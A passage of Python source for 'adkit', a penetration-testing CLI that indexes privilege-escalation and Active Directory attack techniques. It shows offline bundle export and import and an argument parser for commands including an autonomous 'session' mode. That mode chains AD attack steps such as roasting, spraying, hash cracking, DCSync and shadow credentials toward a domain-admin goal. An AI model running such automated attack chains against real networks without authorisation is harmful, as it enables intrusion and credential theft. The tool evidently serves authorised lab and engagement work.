        raise SystemExit(f"cannot export index with invalid source manifest: {exc}") from exc
    entries = []
    for row in conn.execute("SELECT * FROM entries ORDER BY source, name"):
        entries.append({
            "source": row["source"], "name": row["name"],
            "platform": row["platform"], "description": row["description"],
            "meta": json.loads(row["meta"] or "{}"),
            "provenance": source_manifest.get(row["source"]),
            "techniques": [{
                "kind": technique["kind"], "command": technique["command"],
                "notes": technique["notes"], "contexts": technique["contexts"],
                "mitre": technique["mitre"],
                "variants": json.loads(technique["variants"] or "{}"),
            } for technique in techs_for(conn, row["id"])],
        })
    payload = {
        "format": OFFLINE_BUNDLE_FORMAT,
        "format_version": OFFLINE_BUNDLE_VERSION,
        "schema_version": SCHEMA_VERSION,
        "exported_at": datetime.now(timezone.utc).isoformat(),
        "source_manifest": list(source_manifest.values()),
        "entries": entries,
    }
    if getattr(args, "signing_private_key", None):
        payload["bundle_signature"] = _sign_offline_payload(
            payload, args.signing_private_key
        )
    bundle = {**payload, "bundle_sha256": hashlib.sha256(
        _canonical_json(payload)
    ).hexdigest()}
    body = json.dumps(bundle, indent=2, sort_keys=True, ensure_ascii=False) + "\n"
    if args.out:
        path = Path(args.out).expanduser()
        _write_private(path, body)
        print(f"wrote {len(entries)} entries to {path}")
    else:
        print(body, end="")


def _read_offline_bundle(path: Path) -> dict:
    try:
        before = path.lstat()
        if not stat.S_ISREG(before.st_mode):
            raise ValueError("offline bundle must be a regular file")
        flags = os.O_RDONLY | getattr(os, "O_BINARY", 0) | getattr(os, "O_NOFOLLOW", 0)
        descriptor = os.open(path, flags)
        with os.fdopen(descriptor, "rb") as stream:
            opened = os.fstat(stream.fileno())
            if not stat.S_ISREG(opened.st_mode):
                raise ValueError("offline bundle must be a regular file")
            if (before.st_dev, before.st_ino) != (opened.st_dev, opened.st_ino):
                raise ValueError("offline bundle changed while it was being opened")
            if opened.st_size <= 0 or opened.st_size > OFFLINE_IMPORT_MAX_BYTES:
                raise ValueError(
                    f"offline bundle size must be between 1 and {OFFLINE_IMPORT_MAX_BYTES} bytes"
                )
            raw = stream.read(OFFLINE_IMPORT_MAX_BYTES + 1)
    except ValueError:
        raise
    except OSError as exc:
        raise ValueError(f"cannot safely open offline bundle: {type(exc).__name__}") from exc
    if len(raw) > OFFLINE_IMPORT_MAX_BYTES:
        raise ValueError("offline bundle exceeds the import size limit")
    try:
        return json.loads(raw.decode("utf-8"), object_pairs_hook=_unique_json_object)
    except (UnicodeError, json.JSONDecodeError, RecursionError) as exc:
        raise ValueError("offline bundle is not valid UTF-8 JSON or exceeds parser nesting limits") from exc


@closes_connections
def cmd_import(args):
    source_path = Path(args.bundle).expanduser()
    try:
        bundle = _read_offline_bundle(source_path)
        entries, manifest, summary = _validate_offline_bundle(
            bundle, getattr(args, "trusted_public_key", None)
        )
    except (OSError, ValueError, TypeError) as exc:
        raise SystemExit(f"offline import rejected: {exc}") from exc

    DB.parent.mkdir(parents=True, exist_ok=True)
    fd, temporary_name = tempfile.mkstemp(
        prefix=DB.name + ".import.", suffix=".tmp", dir=str(DB.parent)
    )
    os.close(fd)
    staging = Path(temporary_name)
    connection = None
    try:
        connection = sqlite3.connect(staging)
        connection.executescript(SCHEMA)
        counts = {}
        for entry in entries:
            cursor = connection.execute(
                "INSERT INTO entries(source, name, platform, description, meta) "
                "VALUES (?, ?, ?, ?, ?)",
                (entry["source"], entry["name"], entry["platform"],
                 entry["description"], json.dumps(entry["meta"], ensure_ascii=False)),
            )
            entry_id = cursor.lastrowid
            counts[entry["source"]] = counts.get(entry["source"], 0) + 1
            for technique in entry["techniques"]:
                connection.execute(
                    "INSERT INTO techniques(entry_id, kind, command, notes, contexts, mitre, variants) "
                    "VALUES (?, ?, ?, ?, ?, ?, ?)",
                    (entry_id, technique["kind"], technique["command"],
                     technique["notes"], technique["contexts"], technique["mitre"],
                     json.dumps(technique["variants"], ensure_ascii=False)),
                )
            body = "\n".join(
                [entry["description"]] + [
                    technique["command"] + " " + technique["notes"] + " " + technique["kind"]
                    for technique in entry["techniques"]
                ]
            )
            connection.execute(
                "INSERT INTO fts(rowid, source, name, body) VALUES (?, ?, ?, ?)",
                (entry_id, entry["source"], entry["name"], body[:20_000]),
            )
        connection.executemany(
            "INSERT INTO meta(key, value) VALUES (?, ?)",
            [
                ("schema_version", str(SCHEMA_VERSION)),
                ("built_at", datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")),
                ("commits", json.dumps({name: record["revision"]
                                        for name, record in manifest.items()})),
                ("source_manifest", json.dumps(list(manifest.values()),
                                               sort_keys=True, ensure_ascii=False)),
                ("imported_bundle_sha256", summary["bundle_sha256"]),
                ("imported_bundle_exported_at", summary["exported_at"]),
            ],
        )
        connection.commit()
        integrity = connection.execute("PRAGMA integrity_check").fetchone()
        if not integrity or integrity[0] != "ok":
            raise RuntimeError("staged imported index failed SQLite integrity_check")
        connection.close()
        connection = None
        # Flush through a read/write descriptor; Windows FlushFileBuffers
        # requires write access to the underlying file handle.
        with staging.open("rb+") as staged_file:
            os.fsync(staged_file.fileno())
        os.replace(staging, DB)
    except BaseException:
        if connection is not None:
            try:
                connection.close()
            except Exception as cleanup_error:
                print(
                    f"warning: failed to close offline import staging database: {cleanup_error}",
                    file=sys.stderr,
                )
        try:
            staging.unlink(missing_ok=True)
        except OSError as cleanup_error:
            print(
                f"warning: failed to remove offline import staging file: {cleanup_error}",
                file=sys.stderr,
            )
        raise
    print(
        f"imported {len(entries)} entries / {summary['total_techniques']} techniques "
        f"from {source_path} -> {DB}"
    )
    print("  " + "  ".join(f"{key}={value}" for key, value in sorted(counts.items())))




# --------------------------------------------------------------------------- cli


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    if len(argv) == 2 and argv[0] in ("_preview", "_preview_tech"):
        try:
            (preview_entry if argv[0] == "_preview" else preview_tech)(int(argv[1]))
        except sqlite3.Error:
            pass
        return

    parser = argparse.ArgumentParser(
        prog="adkit",
        description="Offline privesc, LOLBAS, Active Directory and methodology reference.",
    )
    parser.add_argument("--version", action="version", version=f"adkit {__version__}")
    parser.add_argument("--config", help="config file (default: ~/.config/adkit/config.yml)")
    parser.add_argument("--profile", help="named config profile")
    sub = parser.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("build", help="clone/refresh sources and (re)build the index")
    p.add_argument("--refresh", action="store_true", help="git pull existing checkouts first")
    p.add_argument("--full", action="store_true", help="ignore the per-source parse cache")
    p.set_defaults(func=cmd_build)

    def search_args(p):
        p.add_argument("query", nargs="*", default=None, help="search terms")
        p.add_argument("-s", "--source", action="append", choices=sorted(REPOS),
                       help="limit to a project (repeatable)")
        p.add_argument("-p", "--platform", help="linux | windows")
        p.add_argument("-k", "--kind", help="technique kind, e.g. shell, Download")
        p.add_argument("-c", "--context", action="append",
                       help="execution context, e.g. sudo, suid (repeatable)")
        p.add_argument("--mitre", action="append", help="MITRE technique id (repeatable)")
        p.add_argument("--have", help="WADComs 'you have': creds, hash, tgt, shell ...")
        p.add_argument("--service", help="WADComs service, e.g. SMB, LDAP")
        p.add_argument("--attack", help="WADComs attack type, e.g. PrivEsc, Enumeration")
        p.add_argument("-n", "--limit", type=int, default=15)
        p.add_argument("--offset", type=int, default=0, help="skip N matches")
        p.add_argument("--sort", choices=["rank", "name", "source"], default="rank")
        p.add_argument("--exact", action="store_true", help="exact entry name only")
        p.add_argument("--dedupe", action="store_true",
                       help="one result per tool, even across sources")
        p.add_argument("--count-only", action="store_true", help="print the match count")
        p.add_argument("--tag", action="append",
                       help="only entries carrying this local tag (repeatable)")
        p.add_argument("--tech-limit", type=int, default=2,
                       help="commands shown per entry in search results")
        p.add_argument("--json", action="store_true")

    p = sub.add_parser("search", help="full-text search across every source")
    search_args(p)
    p.set_defaults(func=cmd_search)

    p = sub.add_parser("pick", help="browse entries in fzf and copy a command")
    search_args(p)
    p.add_argument("--no-copy", action="store_true",
                   help="print the command instead of copying it")
    p.add_argument("--no-save", action="store_true",
                   help="do not log the yanked command to the runbook")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.set_defaults(func=cmd_pick, limit=500, json=False, tech_limit=2)

    p = sub.add_parser("show", help="full detail + every command for one name")
    p.add_argument("name")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_show)

    p = sub.add_parser("ad", help="WADComs techniques, filtered by what you already have")
    p.add_argument("query", nargs="*", default=None)
    p.add_argument("--have", help="creds, hash, tgt, tgs, shell, pfx, no_creds ...")
    p.add_argument("--service", help="SMB, LDAP, Kerberos, MSSQL, RDP ...")
    p.add_argument("--domain", help="fill the recipes with your lab domain (replaces test.local)")
    p.add_argument("--dc", help="DC IP(s), comma-separated, replacing 10.10.10.1")
    p.add_argument("--host", help="workstation IP(s) for shell steps, comma-separated "
                                   "(replaces 10.10.10.1/HOST in Shell transitions)")
    p.add_argument("--attack", help="PrivEsc, Enumeration, LateralMovement, ...")
    p.add_argument("--next", action="store_true",
                   help="show what this credential type unlocks next")
    p.add_argument("--safe", action="store_true",
                   help="with --next, hide write/privilege transitions")
    p.add_argument("--json", action="store_true",
                   help="with --next, print the plan as JSON")
    p.add_argument("--save", action="store_true",
                   help="append this step to the runbook (with --next)")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.add_argument("-n", "--limit", type=int, default=25)
    p.set_defaults(func=cmd_ad, source=None, platform=None, kind=None, context=None,
                  json=False)

    p = sub.add_parser("path", help="find a ranked route between ladder states")
    p.add_argument("--from", dest="start", default="no_creds",
                   help="starting state (default: no_creds)")
    p.add_argument("--to", required=True, help="goal state, e.g. hash or shell")
    p.add_argument("--avoid", help="comma-separated risk classes to avoid: read,credential,write,privilege")
    p.add_argument("--safe", action="store_true", help="exclude write/privilege edges")
    p.add_argument("--commands", action="store_true", help="show each edge's commands")
    p.add_argument("--domain", help="substitute the lab domain")
    p.add_argument("--dc", help="substitute the DC IP(s)")
    p.add_argument("--host", help="substitute the workstation IP(s)")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_path)

    p = sub.add_parser("doctor", help="check the tooling the AD ladder needs on this host")
    p.add_argument("--dc", help="also probe a domain controller (88/389/445); comma-separated "
                                "list accepted")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_doctor)

    p = sub.add_parser("selfcheck", help="prove this install works here: python, index, "
                                         "lock, clipboard, helpers")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selfcheck)

    p = sub.add_parser("fetch", help="pull an artifact from HTTPS, a cloud object URL "
                                      "or SSH and record it locally")
    p.add_argument("target", nargs="?",
                   help="https:// URL, s3:// | gs:// | az:// object, or user@host:/path")
    p.add_argument("--transport", choices=["auto", "http", "ssh"], default="auto")
    p.add_argument("--header", action="append",
                   help="extra request header 'Name: value' (repeatable)")
    p.add_argument("--token-env",
                   help="send 'Authorization: Bearer $VAR' read from this environment variable")
    p.add_argument("--mirror", action="append",
                   help="fallback target tried when the primary fails (repeatable)")
    p.add_argument("--sha256", help="require the fetched bytes to have this digest")
    p.add_argument("--max-bytes", type=int, default=25 * 1024 * 1024,
                   help="refuse objects larger than this (default: 25 MiB)")
    p.add_argument("--timeout", type=float, default=30.0,
                   help="connect/read timeout per attempt in seconds")
    p.add_argument("--retries", type=int, default=2,
                   help="extra passes over the target list (default: 2)")
    p.add_argument("--allow-http", action="store_true",
                   help="permit plain http; only for an isolated lab segment")
    p.add_argument("--insecure", action="store_true",
                   help="skip TLS verification (prints a warning)")
    p.add_argument("--trust-host", action="store_true",
                   help="accept an unseen SSH host key (StrictHostKeyChecking=accept-new)")
    p.add_argument("--output", help="also copy the fetched object to this path (0600)")
    p.add_argument("--list", action="store_true", help="show the intake manifest")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_fetch)

    p = sub.add_parser("validate", help="probe every ladder step against a DC and report what works")
    p.add_argument("--dc", help="DC IP(s), comma-separated (or config/env)")
    p.add_argument("--domain", help="lab domain, substituted into the probed commands")
    p.add_argument("--have", help="only this ladder state (default: all states)")
    p.add_argument("--timeout", type=float, default=2.0, help="TCP probe timeout per port")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_validate)

    p = sub.add_parser("session", help="walk the ladder, run each step and advance on its output")
    p.add_argument("--have", default="no_creds", help="starting ladder state")
    p.add_argument("--domain", help="lab domain (or config/env)")
    p.add_argument("--dc", help="DC IP(s); the first is used (or config/env)")
    p.add_argument("--host", help="workstation IP for shell transitions")
    p.add_argument("--user", help="account name to fill into commands")
    p.add_argument("--password", help="plaintext password")
    p.add_argument("--hash", help="NT hash")
    p.add_argument("--pfx", help="client certificate (pfx)")
    p.add_argument("--users-file", help="username list for roasting/spraying")
    p.add_argument("--ccache", help="Kerberos ccache file")
    p.add_argument("--service", help="prefer this transport (SMB, Kerberos, WinRM ...)")
    p.add_argument("--goal", choices=["tgt", "hash", "shell", "local_admin",
                                      "domain_admin"], default="hash")
    p.add_argument("--crack", action="store_true",
                   help="crack AS-REP/TGS hashes with hashcat and keep going")
    p.add_argument("--wordlist", default="/usr/share/wordlists/rockyou.txt",
                   help="wordlist for --crack")
    p.add_argument("--timeout", type=float, default=300, help="per-command timeout")
    p.add_argument("--yes", action="store_true", help="run steps without asking")
    p.add_argument("--autonomous", action="store_true",
                   help="unattended run: requires separate --yes acknowledgement, never reads stdin, exits "
                        "0 goal / 3 stalled / 4 policy-blocked")
    p.add_argument("--events", help="append a JSONL event journal to this path")
    p.add_argument("--max-steps", type=int, default=0,
                   help="stop after N executed commands (0 = unlimited)")
    p.add_argument("--safe", action="store_true",
                   help="only run read/credential steps")
    p.add_argument("--allow-changes", action="store_true",
                   help="allow write/privilege steps (DCSync, RBCD, shadow credentials)")
    p.add_argument("--targets", help="comma-separated CIDRs/domains the session may touch")
    p.add_argument("--dry-run", action="store_true", help="show the plan, run nothing")
    p.add_argument("--resume", nargs="?", const="last",
                   help="resume a saved session (default: last)")
    p.add_argument("--list-sessions", action="store_true",
                   help="list saved session ids and exit")
    p.add_argument("--session-id", help="id for a new checkpoint")
    p.add_argument("--json", action="store_true", help="with --dry-run, print the plan as JSON")
    p.add_argument("--no-save", action="store_true", help="do not log to the runbook")
    p.add_argument("--no-redact", action="store_true",
                   help="write literal credentials to the runbook (lab use only)")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.set_defaults(func=cmd_session)

    p = sub.add_parser("web", help="local browser UI: pick what you hold, run the next step")
    p.add_argument("--bind", default="127.0.0.1", help="interface to listen on")
    p.add_argument("--port", type=int, default=8765)
    p.add_argument("--timeout", type=float, default=300, help="per-command timeout")
    p.add_argument("--token", help="require this token on API requests "
                                    "(open /#token=... in the browser)")
    p.add_argument("--allow-changes", action="store_true",
                   help="allow write/privilege steps from the UI")
    p.add_argument("--targets", help="comma-separated CIDRs/domains the UI may touch")
    p.set_defaults(func=cmd_web)

    p = sub.add_parser("widget", help="print a Ctrl-G shell binding that yanks a command")
    p.add_argument("--shell", choices=["zsh", "bash", "powershell"])
    p.set_defaults(func=cmd_widget)

    p = sub.add_parser("completion", help="print shell completion for bash, zsh or fish")
    p.add_argument("shell", choices=["bash", "zsh", "fish"])
    p.set_defaults(func=cmd_completion)

    p = sub.add_parser("facets", help="list WADComs 'have', services and attack types")
    p.add_argument("kind", nargs="?", choices=["items", "services", "attacks"])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_facets)

    p = sub.add_parser("stats", help="index contents and freshness")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_stats)

    p = sub.add_parser("config", help="read or write defaults and profiles")
    p.add_argument("action", choices=["path", "list", "get", "set", "unset"])
    p.add_argument("key", nargs="?",
                   help="key, e.g. domain or profiles.goad.domain")
    p.add_argument("value", nargs="?")
    p.set_defaults(func=cmd_config)

    p = sub.add_parser("tag", help="local entry tags for engagement shortlists")
    p.add_argument("action", choices=["add", "remove", "list"])
    p.add_argument("name", nargs="?", help="entry name, e.g. certipy")
    p.add_argument("tags", nargs="*", help="tags to add or remove")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_tag)

    p = sub.add_parser("export", help="create a versioned offline index bundle")
    p.add_argument("-o", "--out", help="write to file instead of stdout")
    p.add_argument("--signing-private-key", help="Ed25519 PEM private key; requires the security extra")
    p.set_defaults(func=cmd_export)

    p = sub.add_parser("import", help="verify and atomically install an offline index bundle")
    p.add_argument("bundle", help="path to an adkit offline JSON bundle")
    p.add_argument("--trusted-public-key", action="append", default=[], help="trusted Ed25519 PEM public key (repeat for rotation overlap)")
    p.set_defaults(func=cmd_import)

    p = sub.add_parser("report", help="export the runbook as a redacted report")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.add_argument("--session", help="session id to include checkpoint metadata")
    p.add_argument("--format", choices=["md", "html", "json"], default="md")
    p.add_argument("--title", default="adkit engagement report")
    p.add_argument("-o", "--out", help="write to a file instead of stdout")
    p.set_defaults(func=cmd_report)

    args = parser.parse_args(argv)
    if isinstance(getattr(args, "query", None), list):
        args.query = " ".join(args.query) or None
    apply_config(args)
    args.func(args)


if __name__ == "__main__":
    main()
